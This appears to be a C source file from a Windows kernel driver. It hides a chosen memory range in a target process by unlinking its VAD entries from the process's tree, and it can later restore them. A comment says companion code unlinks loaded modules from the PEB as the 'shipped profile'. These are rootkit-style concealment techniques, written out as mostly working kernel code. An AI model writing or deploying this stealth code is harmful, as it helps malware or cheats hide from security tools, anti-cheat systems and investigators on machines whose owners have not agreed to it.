// hide.c — C11, Windows x64: hide a private range by AVL-unlinking its VADs, and unlink a loaded module from the PEB.
#include "drv.h"

// Removing nodes from a live process's VAD tree races the memory manager on
// that process. Off by default; the PEB unlink in module.c is the shipped
// profile, and this switch is for a test box only.
#ifndef MC_ALLOW_VAD_SURGERY
#define MC_ALLOW_VAD_SURGERY 0
#endif

static MC_HIDDEN_RANGE* McFindRangeLocked(PEPROCESS process, ULONG64 base, ULONG64 size)
{
    for (PLIST_ENTRY link = g_Mc.HiddenRanges.Flink; link != &g_Mc.HiddenRanges; link = link->Flink)
    {
        MC_HIDDEN_RANGE* record = CONTAINING_RECORD(link, MC_HIDDEN_RANGE, Link);
        if (record->Process == process && record->Base == base && record->Size == size)
            return record;
    }
    return NULL;
}

NTSTATUS McHideRange(PEPROCESS process, ULONG64 base, ULONG64 size)
{
#if !MC_ALLOW_VAD_SURGERY
    UNREFERENCED_PARAMETER(process);
    UNREFERENCED_PARAMETER(base);
    UNREFERENCED_PARAMETER(size);
    return STATUS_NOT_SUPPORTED;
#else
    if (!process || size == 0 || (base & MC_PAGE_MASK) || (size & MC_PAGE_MASK))
        return STATUS_INVALID_PARAMETER;
    if (base >= MC_USER_MAX || base + size < base || base + size > MC_USER_MAX)
        return STATUS_INVALID_PARAMETER;
    if (!McProcessActive(process))
        return STATUS_PROCESS_IS_TERMINATING;

    ExAcquireFastMutex(&g_Mc.Lock);
    BOOLEAN duplicate = McFindRangeLocked(process, base, size) != NULL;
    ExReleaseFastMutex(&g_Mc.Lock);
    if (duplicate)
        return STATUS_ALREADY_REGISTERED;

    PVOID vads[MC_MAX_VADS] = {0};
    ULONG vad_count = 0;
    NTSTATUS status = McVadCollect(process, base, size, vads, &vad_count);
    if (!NT_SUCCESS(status))
        return status;

    PMDL mdl = NULL;
    status = McLockRange(process, base, size, &mdl);
    if (!NT_SUCCESS(status))
        return status;

    MC_HIDDEN_RANGE* record = ExAllocatePool2(POOL_FLAG_NON_PAGED, sizeof(*record), MC_TAG);
    if (!record)
    {
        McUnlockRange(mdl);
        return STATUS_INSUFFICIENT_RESOURCES;
    }

    RtlZeroMemory(record, sizeof(*record));
    record->Process = process;
    record->Base = base;
    record->Size = size;
    record->Mdl = mdl;
    record->VadCount = vad_count;
    for (ULONG i = 0; i < vad_count; i++)
    {
        record->Vads[i].Vad = vads[i];
        record->Vads[i].OriginalFlags = ((MC_MMVAD*)vads[i])->LongFlags;
    }

    ExAcquireFastMutex(&g_Mc.Lock);
    if (McFindRangeLocked(process, base, size))
    {
        ExReleaseFastMutex(&g_Mc.Lock);
        McUnlockRange(mdl);
        ExFreePoolWithTag(record, MC_TAG);
        return STATUS_ALREADY_REGISTERED;
    }

    ObReferenceObject(process);
    McVadRemove(process, vads, vad_count);
    InsertTailList(&g_Mc.HiddenRanges, &record->Link);
    ExReleaseFastMutex(&g_Mc.Lock);

    return STATUS_SUCCESS;
#endif
}

NTSTATUS McUnhideRange(PEPROCESS process, ULONG64 base, ULONG64 size)
{
    ExAcquireFastMutex(&g_Mc.Lock);
    MC_HIDDEN_RANGE* record = McFindRangeLocked(process, base, size);
    if (record)
        RemoveEntryList(&record->Link);
    ExReleaseFastMutex(&g_Mc.Lock);

    if (!record)
        return STATUS_NOT_FOUND;

    if (McProcessActive(process))
    {
        PVOID vads[MC_MAX_VADS];
        for (ULONG i = 0; i < record->VadCount; i++)
            vads[i] = record->Vads[i].Vad;
        McVadRestore(process, vads, record->VadCount);
    }

    McUnlockRange(record->Mdl);
    ObDereferenceObject(process);
    ExFreePoolWithTag(record, MC_TAG);
    return STATUS_SUCCESS;
}

VOID McDropRanges(PEPROCESS process)
{
    for (;;)
    {
        MC_HIDDEN_RANGE* record = NULL;

        ExAcquireFastMutex(&g_Mc.Lock);
        for (PLIST_ENTRY link = g_Mc.HiddenRanges.Flink; link != &g_Mc.HiddenRanges; link = link->Flink)
        {
            MC_HIDDEN_RANGE* candidate = CONTAINING_RECORD(link, MC_HIDDEN_RANGE, Link);
            if (candidate->Process == process)
            {
                record = candidate;
                RemoveEntryList(&record->Link);
                break;
            }
        }
        ExReleaseFastMutex(&g_Mc.Lock);

        if (!record)
            break;

        // The address space is going away; only the pin and our reference need dropping.
        McUnlockRange(record->Mdl);
        ObDereferenceObject(record->Process);
        ExFreePoolWithTag(record, MC_TAG);
    }
}

VOID McUnhideAll(VOID)
{
    for (;;)
    {
        ExAcquireFastMutex(&g_Mc.Lock);
        if (IsListEmpty(&g_Mc.HiddenRanges))
        {
            ExReleaseFastMutex(&g_Mc.Lock);
            break;
        }

        PLIST_ENTRY link = RemoveHeadList(&g_Mc.HiddenRanges);
        ExReleaseFastMutex(&g_Mc.Lock);

        MC_HIDDEN_RANGE* record = CONTAINING_RECORD(link, MC_HIDDEN_RANGE, Link);
        if (McProcessActive(record->Process))
        {
            PVOID vads[MC_MAX_VADS];
            for (ULONG i = 0; i < record->VadCount; i++)
                vads[i] = record->Vads[i].Vad;
            McVadRestore(record->Process, vads, record->VadCount);
        }

        McUnlockRange(record->Mdl);
        ObDereferenceObject(record->Process);
        ExFreePoolWithTag(record, MC_TAG);
    }
}


